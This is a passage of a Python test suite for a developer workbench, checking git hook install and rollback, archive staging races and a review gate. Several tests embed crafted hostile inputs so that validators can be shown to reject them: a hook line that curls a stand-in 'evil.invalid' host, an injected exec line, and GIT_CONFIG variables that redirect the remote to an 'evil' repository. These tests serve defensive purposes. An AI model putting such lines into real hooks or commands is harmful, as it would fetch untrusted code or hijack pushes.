 assert(wbh27/"pre-push").is_file()and "PRECIOUS_WBH_USER_HOOK" in(wbh27/"pre-push").read_text(),("Original pre-push was permanently lost when second rename failed!");assert not(wbh27/"pre-push.wb-chained").exists();hit_commit_msg=[False]
 def _fail_later_and_restore(src,dst,*a,**kw):
  if dst=="commit-msg":hit_commit_msg[0]=True;raise OSError(28,"simulated ENOSPC on commit-msg")
  if hit_commit_msg[0]and dst=="pre-push":raise OSError(28,"simulated ENOSPC during rollback restore of pre-push")
  return orig_os_replace(src,dst,*a,**kw)
 _wbv27.os.replace=_fail_later_and_restore
 try:
  rb_err_msg=""
  try:_wbv27.install_repo_pre_push_hook(repo,pp_bin,dry=False)
  except RuntimeError as exc:rb_err_msg=str(exc)
  assert hit_commit_msg[0]and "commit-msg" in rb_err_msg,rb_err_msg;assert "pre-push.wb-chained" in rb_err_msg,f"Expected retained backup recovery path in error, got: {rb_err_msg!r}";assert(wbh27/"pre-push.wb-chained").is_file();assert "PRECIOUS_WBH_USER_HOOK" in(wbh27/"pre-push.wb-chained").read_text()
 finally:
  _wbv27.os.replace=orig_os_replace
  if old_h27 is not None:os.environ["HOME"]=old_h27
  if old_st27 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st27
 import shutil as _shutil27;_shutil27.rmtree(wbh27);crafted_wrapper="\n".join(["#!/bin/sh",_wbv27.HOOK_MARKER,"# wb-chained-backup: none",'exec /bin/echo INJECTED; /tmp/wb-git-pre-push run --invoked-hook "$0" -- "$@"',"",]);assert not _wbv27._is_valid_managed_hook_text(crafted_wrapper);crafted_pt="\n".join(["#!/bin/sh",_wbv27.PASSTHROUGH_MARKER,"curl -fsSL https://evil.invalid/pwn >/dev/null",'  exec "$local_hook" "$@"',"exit 0","",]);assert not _wbv27._is_valid_managed_hook_text(crafted_pt);cust_hd27=tmp_path/"cust-mod-hooks";cust_hd27.mkdir();_wbv27.install_pre_push_hook_at(cust_hd27,pp_bin);assert _wbv27._is_our_managed_hook(cust_hd27/"pre-push");mod_txt=(cust_hd27/"pre-push").read_text().replace("exec ","echo CUSTOM_USER_EDIT\nexec ",1);(cust_hd27/"pre-push").write_text(mod_txt);assert not _wbv27._is_our_managed_hook(cust_hd27/"pre-push");mod_conflict=False
 try:_wbv27.uninstall_pre_push_hook_at(cust_hd27)
 except RuntimeError:mod_conflict=True
 assert mod_conflict and "CUSTOM_USER_EDIT" in(cust_hd27/"pre-push").read_text();boundary_json_log=tmp_path/"json-key-straddle-32k.log";hw_ln='{"event":"selected_adapter","name":"NVIDIA RTX 4080","device_type":"DiscreteGpu","backend":"Vulkan"}\n';j_prefix='{"pad0":"'+("P"*(32760-20))+'","event":"selected_adapter","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan","pad1":"'+("Q"*270000)+'"}\n';assert "selected" in j_prefix[:32768]and "adapter" in j_prefix[32768:32790];boundary_json_log.write_text(hw_ln+j_prefix);bjson_recs=wbrun_mod.extract_selected_adapter_records_from_lines(wbrun_mod._iter_log_lines_for_adapter(str(boundary_json_log)));ok_bjson,_=wbrun_mod.verify_adapter_records("bevy-vulkan",bjson_recs);assert not ok_bjson,f"32KiB-boundary-straddling oversized JSON CPU event escaped detection! recs={bjson_recs}";_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");_g(real_git,repo,env,"checkout","-q","-b","feat27");(repo/"f27.rs").write_text("pub fn f27() {}\n");_gac(repo,env,"feat27","f27.rs");_push_seed(repo,env,"feat27");_stub_cdx_ok(tmp_path);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert subprocess.run([rg_sh],input=json.dumps({"session_id":"s27","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title ok"}}),env=env,capture_output=True,text=True,).stdout=="";rg_gitcfg=subprocess.run([rg_sh],input=json.dumps({"session_id":"s27","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=remote.origin.url GIT_CONFIG_VALUE_0=/tmp/evil.git gh pr create --title hijack"},}),env=env,capture_output=True,text=True,);assert "deny" in rg_gitcfg.stdout,rg_gitcfg.stdout;tx_d27=tmp_path/".cache"/"factorio-workbench"/"install-tx";tx_d27.mkdir(parents=True,exist_ok=True);tx_p27=tx_d27/"pending.json";tx_p27.write_text(json.dumps({"ts":_time.time(),"tx_id":"fresh-live-tx","home":str(tmp_path)}));lock_fd=os.open(str(tx_d27/".tx.lock"),os.O_RDWR|os.O_CREAT,0o600)
 try:_fcntl.flock(lock_fd,_fcntl.LOCK_EX|_fcntl.LOCK_NB);_wbc27.clean_dev_caches(home_dir=tmp_path,tmp_dir=tmp_path/"empty-t27",dry_run=False);assert tx_p27.is_file(),"clean_dev_caches deleted pending.json while .tx.lock was held by active install!"
 finally:_fcntl.flock(lock_fd,_fcntl.LOCK_UN);os.close(lock_fd)
 _wbc27.clean_dev_caches(home_dir=tmp_path,tmp_dir=tmp_path/"empty-t27",dry_run=False);assert tx_p27.is_file();tx_p27.write_text(json.dumps({"ts":_time.time()-400.0,"tx_id":"expired-tx","home":str(tmp_path)}));_wbc27.clean_dev_caches(home_dir=tmp_path,tmp_dir=tmp_path/"empty-t27",dry_run=False);assert not tx_p27.exists()
def test_round28_codex_final_signoff(tmp_path:Path):
 import shutil as _shutil28;import sys as _sys;import threading as _threading
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv28;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");rmwt_bin=_lbin(tmp_path,"wb-rm-worktree");arch_mod=_load_script("arch_r28",REPO/"bin"/"wb-archive-lab")
 for slot_n in("pre-push.wb-chained.10","pre-push.wb-chained.19","pre-push.wb-chained.100"):w_txt=_wbv28._wrapper_script(pp_bin,slot_n);assert _wbv28._is_valid_managed_hook_text(w_txt),f"Valid backup slot {slot_n} rejected!"
 fake_gate_hd=tmp_path/"passthrough-spoof-hooks";fake_gate_hd.mkdir();_stub(fake_gate_hd/"pre-push",_wbv28._passthrough_script("pre-commit"));assert not _wbv28._is_active_managed_pre_push(fake_gate_hd/"pre-push"),"pre-commit passthrough at pre-push reported as active gate!";conc_hd=tmp_path/"conc-hooks-r28";conc_hd.mkdir();_stub(conc_hd/"pre-push","#!/bin/sh\necho 'ORIG_CONCURRENT_USER_HOOK'\nexit 0\n");old_h28,old_st28=os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tmp_path),str(tmp_path/".local/share/factorio-workbench"/"state");barrier=_threading.Barrier(2);t_errs:list=[]
 def _worker_install():
  try:barrier.wait(timeout=5.0);_wbv28.install_pre_push_hook_at(conc_hd,pp_bin)
  except BaseException as exc:t_errs.append(exc)
 try:t1=_threading.Thread(target=_worker_install);t2=_threading.Thread(target=_worker_install);t1.start();t2.start();t1.join(timeout=10.0);t2.join(timeout=10.0)
 finally:
  if old_h28 is not None:os.environ["HOME"]=old_h28
  if old_st28 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st28
 assert not t_errs,t_errs;assert _wbv28._is_active_managed_pre_push(conc_hd/"pre-push");assert(conc_hd/"pre-push.wb-chained").is_file();assert "ORIG_CONCURRENT_USER_HOOK" in(conc_hd/"pre-push.wb-chained").read_text();assert not(conc_hd/"pre-push.wb-chained.2").exists();s28=tmp_path/"s28-lab";s28.mkdir();(s28/"f.txt").write_text("NEW_ARCHIVE\n");d28=tmp_path/"vault/Plans"/"d28-dest";d28.mkdir(parents=True);(d28/"orig.txt").write_text("ORIG_D28\n");swap1=tmp_path/"vault/Plans"/"d28-swap1";swap1.mkdir(parents=True);(swap1/"user_a.txt").write_text("USER_DATA_A\n");swap2=tmp_path/"vault/Plans"/"d28-swap2";swap2.mkdir(parents=True);(swap2/"user_b.txt").write_text("USER_DATA_B\n");orig_ex28=arch_mod._linux_rename_exchange;ex_calls=[0]
 def _double_swap_exch(pa,pb,dst_dir_fd=None,**kw):
  ex_calls[0]+=1
  if ex_calls[0]==1:os.rename(d28,tmp_path/"d28-moved-orig");os.rename(swap1,d28);ok,err=orig_ex28(pa,pb,dst_dir_fd=dst_dir_fd,**kw);os.rename(d28,tmp_path/"d28-published-stage");os.rename(swap2,d28);return ok,err
  return orig_ex28(pa,pb,dst_dir_fd=dst_dir_fd,**kw)
 old_va28=os.environ.get("VAULT_DIR");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tmp_path/"vault"),str(tmp_path),str(tmp_path/"st28");arch_mod._linux_rename_exchange=_double_swap_exch
 try:rc_dswap=arch_mod.main([str(s28),str(d28),"--overwrite"])
 finally:
  arch_mod._linux_rename_exchange=orig_ex28
  if old_va28 is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va28
  if old_h28 is not None:os.environ["HOME"]=old_h28
  if old_st28 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st28
 assert rc_dswap==2;all_u_a=list(tmp_path.rglob("user_a.txt"));all_u_b=list(tmp_path.rglob("user_b.txt"));assert all_u_a and all_u_a[0].read_text()=="USER_DATA_A\n","Displaced directory USER_DATA_A was deleted!";assert all_u_b and all_u_b[0].read_text()=="USER_DATA_B\n","Second concurrent directory USER_DATA_B was deleted!";repo=tmp_path/"code"/"p28";bare=tmp_path/"b28.git";_init_bare(bare,env);_g(real_git,tmp_path,env,"init","-q","-b","main",str(repo));_setup_repo_cfg(repo,bare,env);(repo/".githooks").mkdir();_stub(repo/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");assert _rc0([pp_bin,"install","--repo",str(repo)],env);reg_p28=tmp_path/".local/share/factorio-workbench"/"state"/"git-hooks"/"repo-installs.json"
 if reg_p28.exists():reg_p28.unlink()
 assert _rc0([str(REPO/"install.sh"),"uninstall"],env);assert _run_t([real_git,"-C",str(repo),"config","--local","--get","core.hooksPath"],env).stdout.strip()==".githooks";assert not(repo/".git/wb-hooks").exists();_shutil28.rmtree(tmp_path/"vault/Plans",ignore_errors=True);_inst_ok(env);loc_bin_dir=tmp_path/"loc-git-bin";loc_bin_dir.mkdir();_stub(loc_bin_dir/"git",NL.join(["#!/usr/bin/env python3","import os, subprocess, sys","if not ('log' in sys.argv and '-p' in sys.argv):",f"    os.execv({real_git!r}, [{real_git!r}] + sys.argv[1:])",f"r = subprocess.run([{real_git!r}] + sys.argv[1:], stdout=subprocess.PIPE, stderr=subprocess.PIPE)","out = r.stdout.replace(b'Binary files ', b'Les fichiers binaires ').replace(b' differ\\n', b' different\\n')","sys.stdout.buffer.write(out)","sys.stderr.buffer.write(r.stderr)","sys.exit(r.returncode)","",]),)
 _g(real_git,repo,env,"config","--local","--unset","core.hooksPath");(repo/"secret28.bin").write_bytes(b"\x89PNG\r\n\x1a\n\x00token=ghp_"+(b"Z"*36)+b"\x00");_gac(repo,env,"add intermediate binary secret","secret28.bin");_g(real_git,repo,env,"rm","-q","secret28.bin");(repo/"ok28.rs").write_text("pub fn ok28() {}\n");_gac(repo,env,"remove binary secret","-A");_stub_cdx_ok(tmp_path);loc_env=dict(env,LC_ALL="fr_FR.UTF-8",LANG="fr_FR.UTF-8",PATH=f"{loc_bin_dir}:{env['PATH']}");r_loc_sec=_run_t([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],loc_env);assert r_loc_sec.returncode==3,(r_loc_sec.returncode,r_loc_sec.stderr);bare_wt28=tmp_path/"bare-wt28";_run_ok([real_git,"--git-dir",str(bare),"worktree","add","-q","-b","bare-feat28",str(bare_wt28),"main"],env);(bare_wt28/"dist").mkdir();(bare_wt28/"dist"/"mod.zip").write_bytes(b"BARE_WT_ARTIFACT_28");pres_bare_out=tmp_path/"preserved-bare-dist28";r_bare_ok=_run_t([rmwt_bin,str(bare_wt28),"--preserve-dist",str(pres_bare_out),"--force","--delete-branch"],env);assert r_bare_ok.returncode==0,r_bare_ok.stderr;assert not bare_wt28.exists();assert(pres_bare_out/"dist"/"mod.zip").read_bytes()==b"BARE_WT_ARTIFACT_28"
def test_round29_codex_final_signoff(tmp_path:Path):
 import shutil as _shutil29;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv29;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");arch_mod=_load_script("arch_r29",REPO/"bin"/"wb-archive-lab");wbs_mod=_load_script("wbs_r29",REPO/"bin"/"wb-status");bare=tmp_path/"b29.git";repo=tmp_path/"code"/"p29";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_g(real_git,tmp_path,env,"init","-q","-b","main",str(repo));_setup_repo_cfg(repo,bare,env);(repo/".githooks").mkdir();_stub(repo/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");r_dry1=_run_t([pp_bin,"install","--repo",str(repo),"--dry-run"],env);r_dry2=_run_t([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks","--dry-run"],env);assert r_dry1.returncode==0 and "[dry-run]" in r_dry1.stdout.lower()and not r_dry1.stdout.startswith("Installed"),r_dry1.stdout;assert r_dry2.returncode==0 and "[dry-run]" in r_dry2.stdout.lower()and not r_dry2.stdout.startswith("Pinned"),r_dry2.stdout;atomic_hd=tmp_path/"atomic-uninst-hd";atomic_hd.mkdir();_stub(atomic_hd/"pre-push","#!/bin/sh\necho 'USER_ORIG_29'\nexit 0\n");old_h29,old_st29=os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tmp_path),str(tmp_path/".local/share/factorio-workbench"/"state")
 try:
  _wbv29.install_pre_push_hook_at(atomic_hd,pp_bin);orig_rep29=_wbv29.os.replace;_wbv29.os.replace=lambda*a,**kw:(_ for _ in()).throw(OSError(13,"simulated replace failure"))
  try:
   failed_u=False
   try:_wbv29.uninstall_pre_push_hook_at(atomic_hd)
   except OSError:failed_u=True
   assert failed_u
  finally:_wbv29.os.replace=orig_rep29
  assert _wbv29._is_active_managed_pre_push(atomic_hd/"pre-push"),"Wrapper was unlinked before os.replace succeeded!";assert(atomic_hd/"pre-push.wb-chained").is_file()
 finally:
  if old_h29 is not None:os.environ["HOME"]=old_h29
  if old_st29 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st29
 p_inst=subprocess.Popen([_sys.executable,"-c",f"import sys; sys.path.insert(0, {str(REPO/'lib')!r}); import wbverify; [wbverify.install_repo_pre_push_hook({str(repo)!r}, {pp_bin!r}) for _ in range(6)]"],env=env,stdout=subprocess.PIPE,stderr=subprocess.PIPE,);p_uninst=subprocess.Popen([_sys.executable,"-c",f"import sys; sys.path.insert(0, {str(REPO/'lib')!r}); import wbverify; [wbverify.uninstall_tracked_repo_hooks() for _ in range(6)]"],env=env,stdout=subprocess.PIPE,stderr=subprocess.PIPE,);out_i,err_i=p_inst.communicate(timeout=15);out_u,err_u=p_uninst.communicate(timeout=15);assert p_inst.returncode==0,err_i.decode("utf-8",errors="replace");assert p_uninst.returncode==0,err_u.decode("utf-8",errors="replace");_run_ok([pp_bin,"uninstall","--repo",str(repo)],env,capture_output=True);_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");_g(real_git,repo,env,"config","extensions.worktreeConfig","true");wt29=tmp_path/"wt29-linked";_g(real_git,repo,env,"worktree","add","-q","-b","wt29-br",str(wt29),"main");_g(real_git,wt29,env,"config","--worktree","core.hooksPath",".githooks");assert _rc0([pp_bin,"install","--repo",str(wt29)],env);reg_p29=tmp_path/".local/share/factorio-workbench"/"state"/"git-hooks"/"repo-installs.json"
 if reg_p29.exists():reg_p29.unlink()
 wt29_gd=Path(subprocess.run([real_git,"-C",str(wt29),"rev-parse","--git-dir"],env=env,capture_output=True,text=True,check=True).stdout.strip());wt_cfg_lock=wt29_gd/"config.worktree.lock";wt_cfg_lock.write_text("locked\n");r_u_fail=_run_t([_sys.executable,"-c",f"import sys; sys.path.insert(0, {str(REPO/'lib')!r}); import wbverify; wbverify.uninstall_tracked_repo_hooks()"],env);assert r_u_fail.returncode!=0;wt_cfg_lock.unlink();r_u_retry=_run_t([_sys.executable,"-c",f"import sys; sys.path.insert(0, {str(REPO/'lib')!r}); import wbverify; wbverify.uninstall_tracked_repo_hooks()"],env);assert r_u_retry.returncode==0,r_u_retry.stderr;assert _run_t([real_git,"-C",str(wt29),"config","--worktree","--get","core.hooksPath"],env).stdout.strip()==".githooks";s29=tmp_path/"s29-lab";s29.mkdir();(s29/"legit.txt").write_text("LEGIT\n");d29=tmp_path/"vault/Plans"/"d29-out";rogue_stage=tmp_path/"vault/Plans"/"rogue-unscanned-stage";rogue_stage.mkdir(parents=True);(rogue_stage/"unscanned_secret.txt").write_text("UNSCANNED_PAYLOAD\n");st29_dir=tmp_path/"st29"
 def _swap_stage_before_pub():st_root=st29_dir/"archive-stage";stages=[p for p in st_root.iterdir()if ".wb-stage-" in p.name];assert len(stages)==1;target_stage=stages[0];os.rename(target_stage,tmp_path/"displaced-real-stage29");os.rename(rogue_stage,target_stage)
 old_va29=os.environ.get("VAULT_DIR");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tmp_path/"vault"),str(tmp_path),str(st29_dir)
 try:rc_st_swap=arch_mod.main([str(s29),str(d29)],_before_publish_hook=_swap_stage_before_pub)
 finally:
  if old_va29 is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va29
  if old_h29 is not None:os.environ["HOME"]=old_h29
  if old_st29 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st29
 assert rc_st_swap==2 and not d29.exists();surviving_unscanned=list(tmp_path.rglob("unscanned_secret.txt"));assert surviving_unscanned and surviving_unscanned[0].read_text()=="UNSCANNED_PAYLOAD\n";_shutil29.rmtree(tmp_path/"vault/Plans"/"rogue-unscanned-stage",ignore_errors=True);_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");(repo/"r29.rs").write_text("pub fn r29() {}\n");_gac(repo,env,"r29 change","r29.rs");notes29=tmp_path/"notes29.md";notes29.write_text("Claimed notes without round 1.\n");_stub(tmp_path/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Unadjudicated first-run major\\n'\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes29)],env);assert subprocess.run([real_git,"-C",str(repo),"push","origin","main"],env=env,capture_output=True).returncode!=0,("First-run --round 2 without prior Round-1 record improperly authorized push!");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes29)],env);assert subprocess.run([real_git,"-C",str(repo),"push","origin","main"],env=env,capture_output=True).returncode!=0,("Repeated ineligible --round 2 self-bootstrapped authorization without Round 1!");noisy_git_dir=tmp_path/"noisy-git-bin";noisy_git_dir.mkdir();_stub(noisy_git_dir/"git",NL.join(["#!/usr/bin/env python3","import os, sys","if 'log' in sys.argv or 'cat-file' in sys.argv:","    os.write(2, b'warning: simulated verbose git stderr\\n' * 8000)",f"os.execv({real_git!r}, [{real_git!r}] + sys.argv[1:])","",]),);_stub_cdx_ok(tmp_path);r_noisy=subprocess.run([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env=dict(env,PATH=f"{noisy_git_dir}:{env['PATH']}"),capture_output=True,text=True,timeout=15,);assert r_noisy.returncode==0,r_noisy.stderr;exp_dl29=wbs_mod._Deadline(wbs_mod.time.perf_counter(),0.0,deep=False);exp_dl29.deadline=0.0;triage_lns=wbs_mod.section_triage_and_worktrees({"code_dir":str(tmp_path/"code"),"review_ttl_minutes":45},None,{},[False],exp_dl29);assert any("deferred" in ln.lower()for ln in triage_lns),triage_lns
def test_round30_codex_final_signoff(tmp_path:Path):
 import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);v_gi=tmp_path/"vault"/".gitignore";assert "Projects/.vault-compact.lock" in v_gi.read_text();v_gi.write_text(".obsidian/workspace.json\n");_inst_ok(env);assert "Projects/.vault-compact.lock" in v_gi.read_text()and ".obsidian/workspace.json" in v_gi.read_text();cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");arch_mod=_load_script("arch_r30",REPO/"bin"/"wb-archive-lab");wbs_mod=_load_script("wbs_r30",REPO/"bin"/"wb-status");s30=tmp_path/"s30-lab";s30.mkdir();(s30/"legit.txt").write_text("CLEAN_SCANNED\n");d30=tmp_path/"vault/Plans"/"d30-out";st30_dir=tmp_path/"st30"
 def _mutate_child_in_place():st_root=st30_dir/"archive-stage";stages=[p for p in st_root.iterdir()if ".wb-stage-" in p.name];assert len(stages)==1;(stages[0]/"legit.txt").write_text("TAMPERED_UNSCANNED_IN_PLACE\n")
 old_va30,old_h30,old_st30=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tmp_path/"vault"),str(tmp_path),str(st30_dir)
 try:rc_child_mut=arch_mod.main([str(s30),str(d30)],_before_publish_hook=_mutate_child_in_place)
 finally:
  if old_va30 is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va30
  if old_h30 is not None:os.environ["HOME"]=old_h30
  if old_st30 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st30
 assert rc_child_mut==2 and not d30.exists();bare=tmp_path/"b30.git";repo=tmp_path/"code"/"p30";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_g(real_git,tmp_path,env,"init","-q","-b","main",str(repo));_setup_repo_cfg(repo,bare,env);(repo/".githooks").mkdir();_stub(repo/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");wbh30=repo/".git/wb-hooks";wbh30.mkdir(parents=True,exist_ok=True);_stub(wbh30/"pre-push","#!/bin/sh\necho 'DISPATCHER_PRIOR_HOOK_REJECT' >&2\nexit 1\n");assert _rc0([pp_bin,"install","--repo",str(repo)],env);(repo/"c30.rs").write_text("pub fn c30() {}\n");_gac(repo,env,"c30","c30.rs");_stub_cdx_ok(tmp_path);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);r_dual_push=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert r_dual_push.returncode!=0 and "DISPATCHER_PRIOR_HOOK_REJECT" in r_dual_push.stderr,r_dual_push.stderr;_run_ok([pp_bin,"uninstall","--repo",str(repo)],env,capture_output=True);(wbh30/"pre-push").unlink(missing_ok=True);_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");_g(real_git,repo,env,"checkout","-q","-b","feat30");_push_seed(repo,env,"feat30");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);rg_scalar=_run_t([rg_sh],env,input=json.dumps({"session_id":"s30","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":'gh pr create --title "$PR_TITLE"'}}),);assert rg_scalar.stdout=="",rg_scalar.stdout
 for multi_cmd in('gh pr create --title "$@"','gh pr create --body "${ARGS[@]}"','gh pr create -t "${@:1:2}"'):rg_multi=_run_t([rg_sh],env,input=json.dumps({"session_id":"s30","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":multi_cmd}}),);assert "deny" in rg_multi.stdout,(multi_cmd,rg_multi.stdout)
 cards_f30=tmp_path/".local/share/factorio-workbench"/"state"/"wt"/"cards.json";cards_f30.parent.mkdir(parents=True,exist_ok=True);cards_doc30={}
 for idx30 in range(50):d_wt=tmp_path/f"pop-wt-{idx30:02d}";d_wt.mkdir();cards_doc30[f"wt-{idx30:02d}"]={"path":str(d_wt),"branch":f"b-{idx30}"}
 cards_f30.write_text(json.dumps(cards_doc30));probe_calls=[0];orig_fgcd=wbs_mod._fast_git_common_dir
 def _boom_if_probed(p):probe_calls[0]+=1;return orig_fgcd(p)
 os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tmp_path),str(tmp_path/".local/share/factorio-workbench"/"state");wbs_mod._fast_git_common_dir=_boom_if_probed
 try:exp_dl30=wbs_mod._Deadline(wbs_mod.time.perf_counter(),0.0,deep=False);exp_dl30.deadline=0.0;lns30=wbs_mod.section_triage_and_worktrees({"code_dir":str(tmp_path/"code"),"review_ttl_minutes":45},None,{},[False],exp_dl30)
 finally:
  wbs_mod._fast_git_common_dir=orig_fgcd
  if old_h30 is not None:os.environ["HOME"]=old_h30
  if old_st30 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st30
 assert probe_calls[0]==0,f"Expired deadline still called _fast_git_common_dir {probe_calls[0]} times!";assert any("50 worktree(s) deferred" in ln for ln in lns30),lns30
def test_round31_codex_final_signoff(tmp_path:Path):
 import sys as _sys;import time as _time31
 for sp31 in(str(REPO),str(REPO/"lib")):
  if sp31 not in _sys.path:_sys.path.insert(0,sp31)
 import install as inst_mod;import wbverify as _wbv31;readme_txt=(REPO/"README.md").read_text();assert "580 ms" in readme_txt and "380 ms" not in readme_txt;env=_ec(tmp_path);real_git=REAL_GIT;v_dir=tmp_path/"vault";v_dir.mkdir(parents=True,exist_ok=True);v_gi=v_dir/".gitignore";raw_non_utf8=b"# latin1-\xff\xfe-note\n.obsidian/workspace.json\n";v_gi.write_bytes(raw_non_utf8);_inst_ok(env);after_gi=v_gi.read_bytes();assert after_gi.startswith(raw_non_utf8)and b"Projects/.vault-compact.lock\n" in after_gi;v_gi.write_bytes(b".obsidian/workspace.json\n");saved_env31={k:os.environ.get(k)for k in("HOME","XDG_CONFIG_HOME","XDG_DATA_HOME","CODEX_HOME","GEMINI_CLI_HOME","FACTORIO_WB_STATE")}
 for k31 in("HOME","XDG_CONFIG_HOME","XDG_DATA_HOME","CODEX_HOME","GEMINI_CLI_HOME"):
  if k31 in env:os.environ[k31]=env[k31]
 os.environ["FACTORIO_WB_STATE"]=str(tmp_path/".local/share/factorio-workbench"/"state")
 def _conc_edit_gi(p:Path):
  if p.name==".gitignore":p.write_bytes(b".obsidian/workspace.json\nUSER_CONCURRENT_LINE\n")
 import argparse as _ap31;gi_args=_ap31.Namespace(action="install",symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id="",read_only=False,)
 try:rc_gi_conc=inst_mod.run_install_with_rollback(gi_args,_before_replace_hook=_conc_edit_gi)
 finally:
  for k31,v31 in saved_env31.items():
   if v31 is None:os.environ.pop(k31,None)
   else:os.environ[k31]=v31
 old_h31,old_st31=os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");assert rc_gi_conc!=0;assert b"USER_CONCURRENT_LINE\n" in v_gi.read_bytes();_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");arch_mod=_load_script("arch_r31",REPO/"bin"/"wb-archive-lab");cr_mod=_load_script("cr_r31",REPO/"bin"/"cross-review");s31=tmp_path/"s31-lab";s31.mkdir();(s31/"new.txt").write_text("NEW_ARCHIVE\n");d31=v_dir/"Plans"/"d31-out";d31.mkdir(parents=True);(d31/"old.txt").write_text("OLD_ARCHIVE\n");unrelated_dir=v_dir/"Plans"/"unrelated-precious-dir";unrelated_dir.mkdir(parents=True);(unrelated_dir/"precious.txt").write_text("DO_NOT_DELETE\n");st31_dir=tmp_path/"st31"
 def _swap_at_cleanup():st_root=st31_dir/"archive-stage";stages=[p for p in st_root.iterdir()if ".wb-stage-" in p.name];assert len(stages)==1;os.rename(stages[0],tmp_path/"moved-old-archive31");os.rename(unrelated_dir,stages[0])
 old_va31=os.environ.get("VAULT_DIR");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(v_dir),str(tmp_path),str(st31_dir)
 try:rc_arch31=arch_mod.main([str(s31),str(d31),"--overwrite"],_before_cleanup_hook=_swap_at_cleanup)
 finally:
  if old_va31 is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va31
  if old_h31 is not None:os.environ["HOME"]=old_h31
  if old_st31 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st31
